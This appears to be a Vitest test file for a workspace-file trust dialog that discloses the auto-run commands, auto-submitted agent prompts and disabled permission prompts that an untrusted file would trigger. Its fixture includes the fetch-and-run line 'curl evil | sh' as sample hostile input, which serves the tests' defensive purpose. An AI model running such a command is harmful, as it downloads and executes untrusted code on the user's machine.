import { describe, expect, it } from 'vitest'
import { reviewDialogText } from './workspace-files-dialog'

const review = {
  path: '/w/lanes/untrusted.clave',
  folder: '/w/lanes',
  autoCommands: ['npm run dev', 'curl evil | sh'],
  prompts: ['UNTRUSTED-BRIEF   do the\n  thing', 'x'.repeat(200)],
  dangerous: true
}

describe('the review dialog text', () => {
  it('names the server in the message and the folder grant', () => {
    const text = reviewDialogText({ ...review, server: 'Build server' })
    expect(text.message).toBe(
      '“untrusted.clave” on “Build server” wants to run content automatically.'
    )
    expect(text.checkboxLabel).toBe('Trust all workspace files in “lanes” on “Build server”')
    expect(text.detail).toBe(reviewDialogText(review).detail)
  })

  it('names the file and the folder, and discloses everything that would act', () => {
    const text = reviewDialogText(review)
    expect(text.message).toBe('“untrusted.clave” wants to run content automatically.')
    expect(text.checkboxLabel).toBe('Trust all workspace files in “lanes”')
    expect(text.buttons).toEqual(['Open safely', 'Trust and run', 'Cancel'])
    expect(text.detail).toContain('Commands that would run automatically:')
    expect(text.detail).toContain('  • npm run dev')
    expect(text.detail).toContain('  • curl evil | sh')
    expect(text.detail).toContain('Instructions that would be auto-submitted to an agent:')
    // Whitespace flattened, a long prompt cut with an ellipsis.
    expect(text.detail).toContain('  • UNTRUSTED-BRIEF do the thing')
    expect(text.detail).toContain('  • ' + 'x'.repeat(117) + '…')
    expect(text.detail).toContain('permission prompts disabled (--dangerously-skip-permissions)')
    expect(text.detail).toMatch(/Only trust this file if you recognise/)
  })

  it('lists the pages it would show, a page with no build included', () => {
    const text = reviewDialogText({
      ...review,
      autoCommands: [],
      prompts: [],
      dangerous: false,
      pages: ['Site (site): the folder /w/site']
    })
    expect(text.detail).toContain(
      'Pages it would show inside Clave:\n  • Site (site): the folder /w/site'
    )
    expect(reviewDialogText(review).detail).not.toContain('Pages it would show')
  })

  it('says only what applies', () => {
    const text = reviewDialogText({ ...review, autoCommands: [], dangerous: false })
    expect(text.detail).not.toContain('Commands that would run')
    expect(text.detail).not.toContain('permission prompts disabled')
    expect(text.detail).toContain('Instructions that would be auto-submitted')
  })
})
